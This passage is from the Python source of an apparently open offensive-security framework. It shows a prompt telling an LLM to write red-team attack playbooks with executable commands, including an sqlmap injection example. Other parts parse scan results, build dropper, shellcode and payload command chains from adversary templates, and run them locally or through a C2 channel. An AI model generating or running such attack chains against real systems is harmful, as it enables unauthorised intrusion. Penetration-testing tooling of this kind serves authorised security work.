        - atomic_id: T1190
            name: Exploit Public-Facing Application
            description: Exploit vulnerability in web application
            command: sqlmap -u http://192.168.1.1/login.php --forms --batch
            service: http
            mitre_info:
            mitre_id: T1190
            mitre_name: Exploit Public-Facing Application""".replace("        ", "")

        # Build the final prompt with explicit YAML instructions
        return f"""
        You are a red team planner tasked with creating ATTACK PLAYBOOKS in YAML format.

        INSTRUCTIONS:
        1. Analyze the target environment below
        2. Generate ATTACK STEPS based on the services detected
        3. Format your ENTIRE response as a YAML document
        4. DO NOT include any explanatory text, thinking, or markdown formatting
        5. ONLY OUTPUT VALID YAML

        THE OUTPUT MUST BE VALID YAML with this exact structure:
        apt_name: [attack name]
        description: [short description]
        steps:
        - atomic_id: [technique id]
            name: [technique name]
            description: [brief description]
            command: [executable command]
            service: [associated service]
            mitre_info:
            mitre_id: [MITRE ATT&CK ID]
            mitre_name: [MITRE technique name]
        - [next step...]

        TARGET ENVIRONMENT:
        {base_prompt}

        {nmap_context}

        Example of valid output format:
        {yaml_template}

        DO NOT INCLUDE ANY TEXT BEFORE OR AFTER THE YAML CONTENT.
        DO NOT INCLUDE ```yaml or ``` MARKERS.
        NEVER USE <think> TAGS.
        YOUR COMPLETE RESPONSE MUST BE VALID YAML AND NOTHING ELSE.
        """.strip().replace("        ", "")

    @cmd2.with_category(reporting_category)
    def process_scan_csv(self, csv_file, ip, port, all_data, processed_ips):
        """Processes a single scan CSV file."""
        with open(csv_file, "r", newline="") as infile:
            reader = csv.DictReader(infile, delimiter=";")
            for row in reader:
                host_entry = next((h for h in all_data["hosts"] if h["ip"] == ip), None)
                if host_entry is None:
                    host_entry = {"ip": ip, "hostnames": [row.get("FQDN", "")], "ports": []}
                    all_data["hosts"].append(host_entry)
                    processed_ips.add(ip)
                if port is not None and port not in host_entry["ports"]:
                    host_entry["ports"].append(port)

                service_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else port,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }
                if service_entry not in all_data["services"]:
                    all_data["services"].append(service_entry)

    def process_vuln_csv(self, csv_file, ip, all_data, processed_ips):
        """Processes a single vulnerability CSV file."""
        with open(csv_file, "r", newline="") as infile:
            reader = csv.DictReader(infile, delimiter=";")
            for row in reader:
                service_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else None,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }

                found_service = next(
                    (
                        s
                        for s in all_data["services"]
                        if s["ip"] == service_entry["ip"]
                        and s["port"] == service_entry["port"]
                        and s["protocol"] == service_entry["protocol"]
                        and s["service"] == service_entry["service"]
                        and s["version"] == service_entry["version"]
                    ),
                    None,
                )
                if not found_service:
                    all_data["services"].append(service_entry)

                vulnerability_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else None,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }

                found_service_for_vuln = next(
                    (
                        s
                        for s in all_data["services"]
                        if s["ip"] == vulnerability_entry["ip"]
                        and s["port"] == vulnerability_entry["port"]
                        and s["protocol"] == vulnerability_entry["protocol"]
                        and s["service"] == vulnerability_entry["service"]
                        and s["version"] == vulnerability_entry["version"]
                    ),
                    None,
                )
                if found_service_for_vuln:
                    if "vulnerabilities" not in found_service_for_vuln:
                        found_service_for_vuln["vulnerabilities"] = []

                    vuln_id = f"{ip}:{row['PORT']}:{row['SERVICE']}"
                    if vuln_id not in [v["id"] for v in found_service_for_vuln["vulnerabilities"] if "id" in v]:
                        found_service_for_vuln["vulnerabilities"].append(
                            {"id": vuln_id, "description": "Known vulnerability (inferred from filename)"}
                        )

    @cmd2.with_category(post_exploitation_category)
    def _load_adversaries(self):
        adversaries = []
        for file in glob.glob("lazyadversaries/*.yaml"):
            with open(file, "r") as f:
                try:
                    data = yaml.safe_load(f)
                    if isinstance(data, list):
                        adversaries.extend(data)
                    elif isinstance(data, dict):
                        adversaries.append(data)
                except Exception as e:
                    print_error(f"Error loading {file}: {e}")
        return adversaries

    def _parse_adversary_args(self, line):
        args = line.split()
        if len(args) == 2:
            return args[0], args[1]
        elif len(args) == 1:
            return args[0], None
        else:
            return "", None

    def _patch_template_if_needed(self, adversary, path, replacements):
        template_path = os.path.join(path, adversary["output_path"], adversary["name"])
        if os.path.exists(template_path):
            with open(template_path, "r") as f:
                content = f.read()
                for key, val in replacements.items():
                    content = content.replace(f"{{{key}}}", str(val))
            with open(template_path, "w") as f:
                f.write(content)

    def _build_command_stack(self, adversary, r):
        return {
            "local": [
                replace_placeholders(adversary["copy_command"], r),
                replace_placeholders(adversary["replace_command"].replace("[shellcode]", "{shellcode}"), r),
                replace_placeholders(adversary["compile"], r),
            ],
            "remote": [
                replace_placeholders(adversary["droper"], r),
                replace_placeholders(adversary["payload"], r),
                replace_placeholders(adversary["clean_cmd"], r),
            ],
        }

    def _display_adversary_info(self, adversary, commands):
        print_msg(f"Id: {adversary['id']}")
        print_msg(f"Name: {adversary['name']}")
        print_msg(f"Technique: {adversary['technique_name']}")
        print_msg(f"Target OS: {adversary['target_os']}")
        print_msg(f"Encoded Cmd: {commands['remote'][1]}")

    def _execute_commands(self, confirm, remote_cmds):
        if confirm == "l":
            for cmd in remote_cmds:
                self.display_toastr(cmd)
                subprocess.run(shlex.split(cmd), capture_output=True)
                time.sleep(1)
        elif confirm == "r":
            for cmd in remote_cmds:
                self.issue_command_to_c2(cmd, self.c2_clientid)
                time.sleep(1)
        else:
            for cmd in remote_cmds:
                subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE).communicate(
                    input=cmd.encode()
                )
                print_msg(f"Command copied: {cmd}")
            print_warn("Execution cancelled.")


def main():
    try:
        ensure_blocking_stdio()
    except Exception:
        pass
    _debug_enabled = bool(config.get("debug", False))
    _configure_logging(
        level=logging.DEBUG if _debug_enabled else logging.INFO,
        console=False,
        file=True,
    )
    if HEADLESS:
        from cli.headless import EXIT_CONFIG, HeadlessRunner

        p = LazyOwnShell()
        p.load_yaml_plugins()
        try:
            p.onecmd("graph")
        except Exception:
            pass

        runner = HeadlessRunner(
            p,
            json_output=startup_ns.json_output,
            profile_path=startup_ns.profile,
        )

        if startup_ns.run_chain:
            commands = [c.strip() for c in startup_ns.run_chain.split(";") if c.strip()]
            if not commands:
                print_error("Empty command chain.")
                sys.exit(EXIT_CONFIG)
            runner.run_chain(commands)
        elif startup_ns.command:
            runner.run_command(startup_ns.command)
        else:
            print_error("Headless mode requires --command or --run-chain.")
            sys.exit(EXIT_CONFIG)

        sys.exit(runner.exit_code)

    p = LazyOwnShell()
    p.load_yaml_plugins()
    try:
        p.onecmd("graph")
    except Exception as e:
        print_error(f"Error: {e}")

    old = startup_ns.old_banner
    if startup_ns.command:
        cmd = startup_ns.command
        subprocess.run(["ip", "a", "show", "scope", "global"])
        p.onecmd("ipp")
        p.onecmd("p")
        p.onecmd(cmd)
        p.cmdloop()
    elif startup_ns.payload:
        payload = startup_ns.payload
        subprocess.run(["ip", "a", "show", "scope", "global"])
        p.onecmd(f"payload {payload}")
        p.onecmd("ipp")

    if NOBANNER is False:
        if not old:
            subprocess.run([sys.executable, "banner.py"])
        print(f"    {RED}{BANNER}{MAGENTA}{BOLD}Autor: {CYAN}{BOLD}{BG_RED}grisUN0{RESET}")

    else:
        p.onecmd("rhost clean")
    p.onecmd("p")
    p.onecmd("ipp")
    _start_user = str(config.get("start_user", "") or "").strip()
    _start_pass = str(config.get("start_pass", "") or "").strip()
    if _start_user and _start_user != "CHANGE_ME" and _start_pass and _start_pass != "CHANGE_ME":
        p.onecmd("createcredentials")
    p.cmdloop()


if __name__ == "__main__":
    main()
